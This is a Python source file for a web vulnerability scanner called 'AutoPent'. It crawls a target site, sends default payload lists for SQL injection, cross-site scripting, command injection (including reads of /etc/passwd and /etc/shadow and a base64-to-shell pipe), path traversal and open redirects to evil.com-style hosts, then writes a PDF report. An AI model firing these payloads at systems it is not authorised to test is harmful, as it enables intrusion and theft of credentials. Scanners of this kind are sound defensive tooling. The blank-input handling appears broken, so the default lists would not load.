import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse
from fpdf import FPDF, HTMLMixin
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor
import logging
import re
import os
import chardet  

# Create folders for logs and reports if they don't exist
os.makedirs('logs', exist_ok=True)
os.makedirs('Reports', exist_ok=True)

# Configure logging with dynamic log file naming
log_filename = f'logs/scanner_{datetime.now().strftime("%Y%m%d_%H%M%S")}.log'
logging.basicConfig(filename=log_filename, level=logging.INFO, 
                    format='%(asctime)s - %(levelname)s - %(message)s')

class PDF(FPDF, HTMLMixin):
    def header(self):
        self.set_font('Arial', 'B', 15)
        self.cell(0, 10, 'Web Vulnerability Scan Report', 0, 1, 'C')

    def footer(self):
        self.set_y(-15)
        self.set_font('Arial', 'I', 8)
        self.cell(0, 10, f'Page {self.page_no()}', 0, 0, 'C')

class WebVulnerabilityScanner:
    def __init__(self, base_url, sql_payloads=None, xss_payloads=None, rce_payloads=None, lfi_payloads=None, redirect_payloads=None):
        self.base_url = base_url
        self.internal_urls = set()
        self.visited_urls = set()
        self.vulnerabilities = {'SQL Injection': [], 'XSS': [], 'RCE': [], 'LFI': [], 'Open Redirect': []}

        # Default payloads if none are provided
        self.sql_payloads = sql_payloads or [
            "' OR '1'='1", "' OR '1'='1' --", "' OR '1'='1' /*", "' OR 1=1#", "' OR '1'='1'#", 
            "' OR '1'='1' -- -", "' OR '1'='1' AND '1'='1", "' OR '1'='1' OR '1'='1'", "' OR '1'='1' OR 1=1#", "' OR 1=1 --"
        ]
        self.xss_payloads = xss_payloads or [
            "<script>alert('XSS')</script>", "<img src=x onerror=alert('XSS')>", "<svg onload=alert('XSS')>",
            "<body onload=alert('XSS')>", "'; alert('XSS');//", "\"; alert('XSS');//", "<iframe src='javascript:alert(XSS)'>",
            "<input type='text' value='\" onfocus='alert(XSS)'>", "<marquee onstart=alert(XSS)>", "<a href='javascript:alert(XSS)'>Click me</a>"
        ]
        self.rce_payloads = rce_payloads or [
            "; ls", "|| ls", "id", "& whoami", "|| whoami", "&& whoami", "| cat /etc/passwd", "&& cat /etc/shadow", 
            "; cat /etc/hosts", "| ls /tmp", "| echo 'YXNo' | base64 -d | sh", "&& echo 'aGk=' | base64 -d"
        ]
        self.lfi_payloads = lfi_payloads or [
            "../../etc/passwd", "../../../etc/passwd", "../../../../etc/passwd", "/etc/passwd", "/etc/shadow", 
            "../../etc/shadow", "../../../etc/shadow", "../../../../etc/shadow", "/etc/hosts", "../../etc/hosts", "../../etc/passwd%00", "/etc/passwd%00"
        ]
        self.redirect_payloads = redirect_payloads or [
            "//evil.com", "http://evil.com", "https://evil.com", "//www.evil.com", "https://www.evil.com", 
            "//attacker.com", "http://attacker.com", "https://attacker.com", "//malicious.com", "https://malicious.com", 
            "%2Fevil.com", "https://%65%76%69%6c.com"
        ]

    def detect_encoding(self, content):
        """Detect encoding using chardet and return the decoded content."""
        result = chardet.detect(content)
        encoding = result['encoding'] or 'utf-8'  # Fallback to 'utf-8' if detection fails
        logging.info(f"Detected encoding: {encoding}")
        return content.decode(encoding, errors='replace')


    def crawl(self, url):
        """Crawl the website to find all internal URLs."""
        try:
            response = requests.get(url)
            response.raise_for_status()

            # Detect encoding and decode content
            content = self.detect_encoding(response.content)
            soup = BeautifulSoup(content, "lxml")

            # Find all links and form actions
            for link in soup.find_all(["a", "link", "script", "img", "iframe", "form"]):
                href = link.get("href")
                src = link.get("src")
                action = link.get("action")

                if href:
                    full_url = urljoin(self.base_url, href)
                elif src:
                    full_url = urljoin(self.base_url, src)
                elif action:
                    full_url = urljoin(self.base_url, action)
                else:
                    continue

                # Parse URL and ensure it's internal
                parsed_url = urlparse(full_url)
                if self.base_url in full_url and full_url not in self.visited_urls:
                    if full_url not in self.internal_urls:
                        self.internal_urls.add(full_url)
                        self.crawl(full_url)  # Recursive crawl

                self.visited_urls.add(full_url)

        except requests.exceptions.HTTPError as http_err:
            logging.error(f"HTTP error occurred while crawling {url}: {http_err}")
        except requests.exceptions.ConnectionError as conn_err:
            logging.error(f"Connection error occurred while crawling {url}: {conn_err}")
        except requests.exceptions.Timeout as timeout_err:
            logging.error(f"Timeout error occurred while crawling {url}: {timeout_err}")
        except requests.exceptions.RequestException as req_err:
            logging.error(f"An error occurred while crawling {url}: {req_err}")

    def test_sql_injection(self, url):
        """Test for SQL injection vulnerability."""
        for payload in self.sql_payloads:
            try:
                response = requests.get(url, params={"id": payload})
                response.raise_for_status()
                content = self.detect_encoding(response.content)
                if re.search(r'error.*sql', content, re.IGNORECASE) or "mysql" in content.lower():
                    self.vulnerabilities['SQL Injection'].append(url)
                    break
            except requests.exceptions.RequestException as e:
                logging.error(f"Error testing SQL injection on {url}: {e}")

    def test_xss(self, url):
        """Test for XSS vulnerability."""
        for payload in self.xss_payloads:
            try:
                response = requests.get(url, params={"q": payload})
                response.raise_for_status()
                content = self.detect_encoding(response.content)
                if payload in content:
                    self.vulnerabilities['XSS'].append(url)
                    break
            except requests.exceptions.RequestException as e:
                logging.error(f"Error testing XSS on {url}: {e}")

    def test_rce(self, url):
        """Test for RCE vulnerability."""
        for payload in self.rce_payloads:
            try:
                response = requests.get(url, params={"cmd": payload})
                response.raise_for_status()
                content = self.detect_encoding(response.content)
                if "uid=" in content or "gid=" in content:
                    self.vulnerabilities['RCE'].append(url)
                    break
            except requests.exceptions.RequestException as e:
                logging.error(f"Error testing RCE on {url}: {e}")

    def test_lfi(self, url):
        """Test for Local File Inclusion (LFI) vulnerability."""
        for payload in self.lfi_payloads:
            try:
                response = requests.get(url, params={"file": payload})
                response.raise_for_status()
                content = self.detect_encoding(response.content)
                if "root:x:" in content or "www-data" in content:
                    self.vulnerabilities['LFI'].append(url)
                    break
            except requests.exceptions.RequestException as e:
                logging.error(f"Error testing LFI on {url}: {e}")

    def test_open_redirect(self, url):
        """Test for Open Redirect vulnerability."""
        for payload in self.redirect_payloads:
            try:
                response = requests.get(url, params={"redirect": payload}, allow_redirects=False)
                content = self.detect_encoding(response.content)
                if response.status_code in [301, 302, 303, 307, 308] and payload in response.headers.get('Location', ''):
                    self.vulnerabilities['Open Redirect'].append(url)
                    break
            except requests.exceptions.RequestException as e:
                logging.error(f"Error testing Open Redirect on {url}: {e}")

    def scan(self, sql_check=True, xss_check=True, rce_check=True, lfi_check=True, redirect_check=True):
        """Scan all internal URLs for vulnerabilities based on user selections."""
        with ThreadPoolExecutor(max_workers=10) as executor:
            futures = []
            for url in self.internal_urls:
                if sql_check:
                    futures.append(executor.submit(self.test_sql_injection, url))
                if xss_check:
                    futures.append(executor.submit(self.test_xss, url))
                if rce_check:
                    futures.append(executor.submit(self.test_rce, url))
                if lfi_check:
                    futures.append(executor.submit(self.test_lfi, url))
                if redirect_check:
                    futures.append(executor.submit(self.test_open_redirect, url))

            for future in futures:
                future.result()  # Wait for all tasks to complete

    def generate_pdf_report(self, filename):
        """Generate a professional PDF report of the findings in a specified format."""
        pdf = PDF()
        pdf.add_page()
        pdf.set_font("Arial", "B", 24)
        pdf.cell(0, 20, "AutoPent - Web Vulnerability Scan Report", 0, 1, 'C')
        pdf.ln(10)
        pdf.set_font("Arial", size=12)
        pdf.cell(0, 10, f"Target URL: {self.base_url}", 0, 1, 'L')
        pdf.cell(0, 10, f"Scan Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}", 0, 1, 'L')
        pdf.ln(10)
        pdf.set_font("Arial", "B", 16)
        pdf.cell(0, 10, "Vulnerabilities Summary", 0, 1, 'L')
        pdf.set_font("Arial", size=12)

        # Summary of each type of vulnerability
        for vul_type, urls in self.vulnerabilities.items():
            pdf.cell(0, 10, f"{vul_type}: {len(urls)} vulnerabilities found", 0, 1, 'L')

        pdf.ln(10)

        # Detailed Vulnerabilities Section
        pdf.set_font("Arial", "B", 16)
        pdf.cell(0, 10, "Detailed Vulnerabilities", 0, 1, 'L')
        pdf.ln(5)
        
        # List each type of vulnerability with the affected URLs
        for vul_type, urls in self.vulnerabilities.items():
            if urls:
                pdf.set_font("Arial", "B", 14)
                pdf.cell(0, 10, f"{vul_type}:", 0, 1, 'L')
                pdf.set_font("Arial", size=12)
                
                # List each URL affected
                for url in urls:
                    pdf.multi_cell(0, 10, url)
                pdf.ln(5)

        # Save the PDF report
        report_path = os.path.join("Reports", filename)
        pdf.output(report_path)
        logging.info(f"Report saved to {report_path}")

if __name__ == "__main__":
    base_url = input("Enter the URL to scan: ").strip()
    sql_payloads = input("Enter SQL Injection payloads (comma-separated, leave empty for defaults): ").split(',')
    xss_payloads = input("Enter XSS payloads (comma-separated, leave empty for defaults): ").split(',')
    rce_payloads = input("Enter RCE payloads (comma-separated, leave empty for defaults): ").split(',')
    lfi_payloads = input("Enter LFI payloads (comma-separated, leave empty for defaults): ").split(',')
    redirect_payloads = input("Enter Open Redirect payloads (comma-separated, leave empty for defaults): ").split(',')

    scanner = WebVulnerabilityScanner(
        base_url, sql_payloads or None, xss_payloads or None, rce_payloads or None, lfi_payloads or None, redirect_payloads or None
    )
    scanner.crawl(base_url)
    scanner.scan()
    scanner.generate_pdf_report(f"vulnerability_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.pdf")
